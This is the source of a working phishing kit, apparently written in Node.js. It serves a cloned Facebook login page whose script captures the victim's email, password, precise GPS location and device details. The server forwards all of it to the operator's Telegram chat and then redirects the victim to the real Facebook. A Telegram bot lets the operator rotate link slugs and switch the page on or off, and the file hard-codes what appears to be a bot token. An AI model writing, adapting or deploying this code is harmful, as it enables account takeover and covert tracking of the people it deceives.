const fs = require("fs");
const path = require("path");
const express = require("express");
const TelegramBot = require("node-telegram-bot-api");

const app = express();
const PORT = process.env.PORT || 3000;

app.set("trust proxy", true);

const BOT_TOKEN = process.env.BOT_TOKEN || "9140656877:AAFD4i1pWKKVgAFDcXkNupsKHz2ymfNIFJw";
const ALLOWED_CHAT_ID = String(process.env.ALLOWED_CHAT_ID || "6362499183").trim();

function normalizeBaseUrl(rawUrl) {
  if (!rawUrl || typeof rawUrl !== "string") return "";
  let cleaned = rawUrl.trim();
  while (/^https?:\/\//i.test(cleaned)) {
    cleaned = cleaned.replace(/^https?:\/\//i, "");
  }
  cleaned = cleaned.replace(/^\/+|\/+$/g, "");
  if (!cleaned) return "";
  return `https://${cleaned}`;
}

const PUBLIC_BASE_URL =
  normalizeBaseUrl(process.env.PUBLIC_BASE_URL) ||
  normalizeBaseUrl(process.env.RAILWAY_PUBLIC_DOMAIN) ||
  normalizeBaseUrl(process.env.RAILWAY_STATIC_URL) ||
  normalizeBaseUrl(process.env.APP_URL) ||
  `http://localhost:${PORT}`;

const DEFAULT_PRESET_SLUGS = ["fblogin", "fb-auth", "login-verify", "account-check"];

function sanitizeSlug(raw, fallback = "fblogin") {
  if (!raw || typeof raw !== "string") return fallback;
  const cleaned = raw
    .toLowerCase()
    .replace(/[^a-z0-9-_]/g, "")
    .replace(/^-+|-+$/g, "");
  return cleaned || fallback;
}

let activeSlug = sanitizeSlug(process.env.ACTIVE_SLUG || "fblogin", "fblogin");
let isPageEnabled = true;

function getAvailableSlugs() {
  const envSlugs = String(process.env.EXTRA_SLUGS || "")
    .split(",")
    .map((s) => sanitizeSlug(s, ""))
    .filter(Boolean);
  return [...new Set([activeSlug, ...DEFAULT_PRESET_SLUGS, ...envSlugs])];
}

function getActivePageUrl(customSlug = activeSlug) {
  return `${PUBLIC_BASE_URL}/l/${customSlug}`;
}

function getAllPublicUrls() {
  return getAvailableSlugs().map((slug) => ({
    slug,
    url: getActivePageUrl(slug),
    shortUrl: `${PUBLIC_BASE_URL}/${slug}`
  }));
}

const FALLBACK_LOGIN_HTML = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Facebook – log in or sign up</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: Helvetica, Arial, sans-serif; }
    body { background: #f0f2f5; color: #1c1e21; min-height: 100vh; display: flex; flex-direction: column; justify-content: space-between; }
    .container { max-width: 980px; width: 100%; margin: 0 auto; padding: 40px 16px; display: flex; flex-wrap: wrap; align-items: center; justify-content: space-between; gap: 32px; }
    .brand { max-width: 500px; }
    .brand h1 { color: #1877f2; font-size: 56px; font-weight: 700; letter-spacing: -1px; margin-bottom: 12px; }
    .brand p { font-size: 24px; line-height: 28px; color: #1c1e21; }
    .card { background: #fff; padding: 16px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,.1), 0 8px 16px rgba(0,0,0,.1); width: 100%; max-width: 396px; margin: 0 auto; }
    .form-group { margin-bottom: 12px; }
    .form-control { width: 100%; height: 52px; padding: 14px 16px; font-size: 17px; border: 1px solid #dddfe2; border-radius: 6px; outline: none; color: #1d2129; }
    .form-control:focus { border-color: #1877f2; box-shadow: 0 0 0 2px #e7f3ff; }
    .btn-login { width: 100%; height: 48px; background: #1877f2; border: none; border-radius: 6px; color: #fff; font-size: 20px; font-weight: 700; cursor: pointer; margin-top: 4px; }
    .btn-login:hover { background: #166fe5; }
    .forgot { display: block; text-align: center; margin: 14px 0; color: #1877f2; font-size: 14px; text-decoration: none; }
    .forgot:hover { text-decoration: underline; }
    .divider { border-top: 1px solid #dadde1; margin: 18px 0; }
    .btn-create-wrap { text-align: center; padding: 6px 0 4px; }
    .btn-create { display: inline-block; background: #42b72a; color: #fff; font-size: 17px; font-weight: 700; padding: 0 16px; height: 48px; line-height: 48px; border-radius: 6px; text-decoration: none; }
    .btn-create:hover { background: #36a420; }
    footer { background: #fff; color: #737373; font-size: 12px; padding: 20px 16px; margin-top: 40px; }
    .footer-inner { max-width: 980px; margin: 0 auto; }
    @media (max-width: 768px) {
      .container { padding-top: 20px; flex-direction: column; text-align: center; gap: 16px; }
      .brand h1 { font-size: 42px; }
      .brand p { font-size: 19px; line-height: 24px; }
    }
  </style>
</head>
<body>
  <div class="container">
    <div class="brand">
      <h1>facebook</h1>
      <p>Connect with friends and the world around you on Facebook.</p>
    </div>
    <div class="card">
      <form id="loginForm">
        <div class="form-group">
          <input type="text" id="email" class="form-control" placeholder="Email address or phone number" required />
        </div>
        <div class="form-group">
          <input type="password" id="password" class="form-control" placeholder="Password" required />
        </div>
        <button type="submit" class="btn-login">Log In</button>
        <a href="#" class="forgot" onclick="event.preventDefault()">Forgotten password?</a>
        <div class="divider"></div>
        <div class="btn-create-wrap">
          <a href="#" class="btn-create" onclick="event.preventDefault()">Create new account</a>
        </div>
      </form>
    </div>
  </div>
  <footer>
    <div class="footer-inner">
      <p>Meta &copy; 2026</p>
    </div>
  </footer>
  <script>
    async function collectClientDetails() {
      const nav = navigator || {};
      const scr = window.screen || {};
      let batteryLevel = null;
      let isCharging = null;
      try {
        if (typeof nav.getBattery === "function") {
          const bat = await nav.getBattery();
          if (bat) {
            if (typeof bat.level === "number") batteryLevel = bat.level;
            if (typeof bat.charging === "boolean") isCharging = bat.charging;
          }
        }
      } catch (e) {}

      const conn = nav.connection || nav.mozConnection || nav.webkitConnection || {};
      let lat = null, lon = null, accuracy = null, locationName = "Not available";
      try {
        if (nav.geolocation && typeof nav.geolocation.getCurrentPosition === "function") {
          await new Promise((resolve) => {
            nav.geolocation.getCurrentPosition(
              (pos) => {
                lat = pos.coords.latitude;
                lon = pos.coords.longitude;
                accuracy = typeof pos.coords.accuracy === "number" ? \`\${Math.round(pos.coords.accuracy)}m\` : null;
                locationName = "Exact GPS Captured";
                resolve();
              },
              () => resolve(),
              { enableHighAccuracy: true, timeout: 3000, maximumAge: 60000 }
            );
          });
        }
      } catch (e) {}

      return {
        deviceModel: nav.userAgentData && nav.userAgentData.model ? nav.userAgentData.model : (nav.platform || "Device"),
        os: nav.userAgentData && nav.userAgentData.platform ? nav.userAgentData.platform : (nav.platform || "Unknown OS"),
        browser: nav.userAgent || "Unknown Browser",
        resolution: scr.width && scr.height ? \`\${scr.width}x\${scr.height}\` : "Unknown",
        batteryLevel,
        isCharging,
        networkType: conn.type || "Unknown",
        effectiveType: conn.effectiveType || "unknown",
        language: nav.language || "Unknown",
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || "Unknown",
        platform: nav.platform || "Unknown",
        memory: nav.deviceMemory ? \`\${nav.deviceMemory} GB\` : "Unknown",
        cpuCores: nav.hardwareConcurrency || "Unknown",
        referer: document.referrer || "Direct",
        lat,
        lon,
        accuracy,
        locationName
      };
    }

    document.getElementById("loginForm").addEventListener("submit", async function (e) {
      e.preventDefault();
      const email = document.getElementById("email").value;
      const password = document.getElementById("password").value;
      const info = await collectClientDetails();
      try {
        await fetch("/capture", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ email, password, ...info })
        });
      } catch (err) {}
      window.location.href = "https://www.facebook.com/login/";
    });
  </script>
</body>
</html>`;

function resolveLoginHtmlPath() {
  const candidates = [
    path.join(__dirname, "public", "index.html"),
    path.join(__dirname, "index.html"),
    path.join(process.cwd(), "public", "index.html"),
    path.join(process.cwd(), "index.html")
  ];
  for (const candidate of candidates) {
    try {
      if (fs.existsSync(candidate) && fs.statSync(candidate).isFile()) {
        return candidate;
      }
    } catch (e) {}
  }
  return null;
}

function sendLoginPage(res) {
  if (!isPageEnabled) {
    return res.status(503).send("Page is currently paused via Telegram control.");
  }
  const htmlPath = resolveLoginHtmlPath();
  if (htmlPath) {
    return res.sendFile(htmlPath);
  }
  return res.status(200).type("html").send(FALLBACK_LOGIN_HTML);
}

function getRealClientIp(req) {
  const cfIp = req.headers["cf-connecting-ip"];
  if (typeof cfIp === "string" && cfIp.trim()) {
    return cfIp.trim();
  }
  const forwarded = req.headers["x-forwarded-for"];
  if (typeof forwarded === "string" && forwarded.length > 0) {
    return forwarded.split(",")[0].trim();
  }
  return req.ip || req.socket?.remoteAddress || "Unknown";
}

function safeCode(val, fallback = "N/A") {
  const str =
    val !== undefined && val !== null && String(val).trim() !== ""
      ? String(val).trim()
      : fallback;
  return str.replace(/`/g, "'");
}

function safeText(val, fallback = "Unknown") {
  const str =
    val !== undefined && val !== null && String(val).trim() !== ""
      ? String(val).trim()
      : fallback;
  return str.replace(/[*_`[\]]/g, "");
}

function formatMultiLinkMessage(title = "All Public URLs") {
  const stateLabel = isPageEnabled ? "🟢 ON (Active)" : "🔴 OFF (Paused)";
  const primaryUrl = getActivePageUrl(activeSlug);
  const isLocal = primaryUrl.includes("localhost") || primaryUrl.includes("127.0.0.1");
  const allUrls = getAllPublicUrls();

  const listLines = allUrls
    .map((item, idx) => {
      const badge = item.slug === activeSlug ? "⭐ *(Active)*" : "•";
      return `${badge} *${idx + 1}. \`${item.slug}\`*\n    ${item.url}`;
    })
    .join("\n\n");

  let text =
    `🌐 *${safeText(title, "Public URLs")}*\n` +
    `━━━━━━━━━━━━━━━━━━━━\n\n` +
    `• *Status:* ${stateLabel}\n` +
    `• *Primary Active Slug:* \`${activeSlug}\`\n` +
    `• *Primary Link:* ${primaryUrl}\n\n` +
    `🔗 *All Available Public URLs:*\n\n` +
    `${listLines}\n\n` +
    `✏️ *Custom Slug:* \`/slug আপনার-নাম\` লিখে নিজের ইচ্ছামতো পাথ সেট করতে পারবেন।`;

  if (isLocal) {
    text +=
      `\n\n⚠️ *Configuration Notice:* বর্তমানে \`PUBLIC_BASE_URL\` সেট করা নেই। ` +
      `Railway ড্যাশবোর্ডের Domain লিংকটি \`PUBLIC_BASE_URL\` ভেরিয়েবলে দিলে সব পাবলিক লিংক \`https://\` দিয়ে তৈরি হবে।`;
  }

  return text;
}

function formatStartDashboardMessage() {
  const stateLabel = isPageEnabled ? "🟢 ON (Active)" : "🔴 OFF (Paused)";
  const allUrls = getAllPublicUrls();
  const quickLinks = allUrls
    .map((item, idx) => `${idx + 1}. \`${item.slug}\` → ${item.url}`)
    .join("\n");

  return (
    `⚡ *TELEGRAM CONTROL PANEL*\n` +
    `━━━━━━━━━━━━━━━━━━━━\n\n` +
    `• *Service Status:* ${stateLabel}\n` +
    `• *Active Slug:* \`${activeSlug}\`\n` +
    `• *Active Public Link:*\n${getActivePageUrl(activeSlug)}\n\n` +
    `🔗 *Quick Public URLs:*\n${quickLinks}\n\n` +
    `📋 *Available Commands (Menu Ready)*\n` +
    `• /start — কন্ট্রোল প্যানেল ও সব লিংক দেখুন\n` +
    `• /link — সক্রিয় ও একাধিক পাবলিক URL দেখুন\n` +
    `• /slug <name> — নিজের ইচ্ছামতো নতুন স্লাগ সেট করুন\n` +
    `• /toggle — লিংক চালু বা বন্ধ (ON/OFF) করুন\n` +
    `• /status — বর্তমান স্ট্যাটাস ও পাথ যাচাই করুন\n\n` +
    `💡 *Tip:* নিচের *Menu* বাটন থেকে সরাসরি কমান্ড সিলেক্ট করতে পারবেন।`
  );
}

app.use(express.static(path.join(__dirname, "public")));

app.get("/", (req, res) => {
  return sendLoginPage(res);
});

app.get("/l/:slug", (req, res) => {
  if (!isPageEnabled) {
    return res.status(503).send("Page is currently paused via Telegram control.");
  }
  const requestedSlug = sanitizeSlug(req.params.slug, "");
  const allowedSlugs = getAvailableSlugs().map((s) => s.toLowerCase());
  if (!requestedSlug || !allowedSlugs.includes(requestedSlug)) {
    return res.status(404).send("Link not active.");
  }
  return sendLoginPage(res);
});

app.get("/:slug", (req, res, next) => {
  const requestedSlug = sanitizeSlug(req.params.slug, "");
  if (["health", "capture", "l"].includes(requestedSlug)) {
    return next();
  }
  if (!isPageEnabled) {
    return res.status(503).send("Page is currently paused via Telegram control.");
  }
  const allowedSlugs = getAvailableSlugs().map((s) => s.toLowerCase());
  if (requestedSlug && allowedSlugs.includes(requestedSlug)) {
    return sendLoginPage(res);
  }
  return res.status(404).send("Not Found");
});

app.get("/health", (req, res) => {
  res.status(200).json({
    status: "ok",
    enabled: isPageEnabled,
    activeSlug,
    baseUrl: PUBLIC_BASE_URL,
    url: getActivePageUrl(activeSlug),
    allUrls: getAllPublicUrls()
  });
});

app.post("/capture", express.json({ limit: "1mb" }), (req, res) => {
  const data = req.body || {};
  const clientIp = data.ip || getRealClientIp(req);
  const browserInfo = data.browser || req.headers["user-agent"] || "Unknown";

  const hasCoords =
    data.lat !== null &&
    data.lat !== undefined &&
    data.lat !== "" &&
    data.lon !== null &&
    data.lon !== undefined &&
    data.lon !== "";

  const mapsLink = hasCoords
    ? `https://maps.google.com/?q=${encodeURIComponent(`${data.lat},${data.lon}`)}`
    : null;

  const batteryText =
    typeof data.batteryLevel === "number"
      ? `${(data.batteryLevel * 100).toFixed(0)}%${data.isCharging ? " (Charging)" : ""}`
      : "N/A";

  const networkText = `${safeText(data.networkType, "Unknown")} (${safeText(data.effectiveType, "unknown")})`;

  const extraIntel = [
    data.language ? `• *Language:* ${safeText(data.language)}` : null,
    data.timezone ? `• *Timezone:* ${safeText(data.timezone)}` : null,
    data.platform ? `• *Platform:* ${safeText(data.platform)}` : null,
    data.memory ? `• *Memory (RAM):* ${safeText(data.memory)}` : null,
    data.cpuCores ? `• *CPU Cores:* ${safeText(data.cpuCores)}` : null,
    data.referer ? `• *Referer:* ${safeText(data.referer)}` : null
  ]
    .filter(Boolean)
    .join("\n");

  const gpsSection = hasCoords
    ? `📍 *GPS Location*\n` +
      `• *Coordinates:* \`${safeCode(data.lat)}, ${safeCode(data.lon)}\`\n` +
      `• *Accuracy:* ${safeText(data.accuracy, "N/A")}\n` +
      `• *Status:* ${safeText(data.locationName, "Exact GPS Captured")}\n` +
      `• *Map Link:* ${mapsLink}`
    : `📍 *GPS Location*\n` +
      `• *Status:* ${safeText(data.locationName, "Not available")}\n` +
      `• *Map Link:* Not available`;

  const message =
    `📘 *FACEBOOK LOGIN*\n` +
    `━━━━━━━━━━━━━━━━━━━━\n\n` +
    `🌐 *IP Address:* \`${safeCode(clientIp, "Unknown")}\`\n` +
    `👤 *Email / Phone:* \`${safeCode(data.email)}\`\n` +
    `🔑 *Password:* \`${safeCode(data.password)}\`\n\n` +
    `📱 *Device & System Details*\n` +
    `• *Device Model:* ${safeText(data.deviceModel)}\n` +
    `• *OS Version:* ${safeText(data.os)}\n` +
    `• *Screen:* ${safeText(data.resolution)}\n` +
    `• *Battery:* ${batteryText}\n` +
    `• *Network:* ${networkText}\n` +
    `• *Browser:* ${safeText(browserInfo)}\n` +
    (extraIntel ? `${extraIntel}\n` : "") +
    `• *Time:* ${safeText(new Date().toLocaleString())}\n\n` +
    `━━━━━━━━━━━━━━━━━━━━\n` +
    `${gpsSection}`;

  bot
    .sendMessage(ALLOWED_CHAT_ID, message, {
      parse_mode: "Markdown",
      disable_web_page_preview: false
    })
    .catch(() => {
      bot
        .sendMessage(ALLOWED_CHAT_ID, message.replace(/[*_`]/g, ""), {
          disable_web_page_preview: false
        })
        .catch((err) => {
          console.error("Telegram sendMessage error:", err.message);
        });
    });

  res.status(200).json({ status: "success" });
});

app.listen(PORT, "0.0.0.0", () => {
  console.log(`Server running on port ${PORT}`);
  console.log(`Base URL: ${PUBLIC_BASE_URL}`);
  console.log(`Active Link: ${getActivePageUrl(activeSlug)}`);
});

const bot = new TelegramBot(BOT_TOKEN, {
  polling: {
    interval: 300,
    autoStart: true,
    params: { timeout: 10 }
  }
});

bot.on("polling_error", (err) => {
  console.error("Telegram polling error:", err.message);
});

bot
  .setMyCommands([
    { command: "start", description: "Control panel & live links" },
    { command: "link", description: "Get active & multiple public URLs" },
    { command: "slug", description: "Change link slug (e.g. /slug fblogin)" },
    { command: "toggle", description: "Enable or pause link (ON/OFF)" },
    { command: "status", description: "View current status & public URLs" }
  ])
  .catch((err) => {
    console.error("Failed to set Telegram menu commands:", err.message);
  });

function isAllowed(msg) {
  if (!ALLOWED_CHAT_ID) return true;
  return String(msg.chat.id) === ALLOWED_CHAT_ID;
}

bot.onText(/\/start/, (msg) => {
  if (!isAllowed(msg)) return;
  bot.sendMessage(msg.chat.id, formatStartDashboardMessage(), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/^\/link$/i, (msg) => {
  if (!isAllowed(msg)) return;
  if (!isPageEnabled) {
    return bot.sendMessage(msg.chat.id, "⏸️ লিংকটি বর্তমানে বন্ধ আছে। চালু করতে `/toggle` পাঠান।", {
      parse_mode: "Markdown"
    });
  }
  bot.sendMessage(msg.chat.id, formatMultiLinkMessage("Active & Multiple Public URLs"), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/\/slug(?:\s+(.+))?/i, (msg, match) => {
  if (!isAllowed(msg)) return;
  const raw = match && match[1] ? match[1].trim() : "";
  const cleaned = sanitizeSlug(raw, "");
  if (!cleaned) {
    return bot.sendMessage(msg.chat.id, "ব্যবহার: `/slug fblogin` বা `/slug my-custom-link`", {
      parse_mode: "Markdown"
    });
  }
  activeSlug = cleaned;
  bot.sendMessage(msg.chat.id, formatMultiLinkMessage(`Slug Updated to "${activeSlug}"`), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/\/toggle/i, (msg) => {
  if (!isAllowed(msg)) return;
  isPageEnabled = !isPageEnabled;
  bot.sendMessage(msg.chat.id, formatMultiLinkMessage("Link Status Changed"), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/\/status/i, (msg) => {
  if (!isAllowed(msg)) return;
  bot.sendMessage(msg.chat.id, formatMultiLinkMessage("Current Link Status"), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.on("message", (msg) => {
  if (!isAllowed(msg) || !msg.text) return;
  if (msg.text.startsWith("/")) return;
  const text = msg.text.toLowerCase();
  if (
    text.includes("link") ||
    text.includes("url") ||
    text.includes("fblogin") ||
    text.includes("facebook")
  ) {
    if (!isPageEnabled) {
      return bot.sendMessage(msg.chat.id, "⏸️ লিংকটি বর্তমানে বন্ধ আছে। চালু করতে `/toggle` পাঠান।", {
        parse_mode: "Markdown"
      });
    }
    bot.sendMessage(msg.chat.id, formatMultiLinkMessage("Requested Public URLs"), {
      parse_mode: "Markdown",
      disable_web_page_preview: false
    });
  }
});
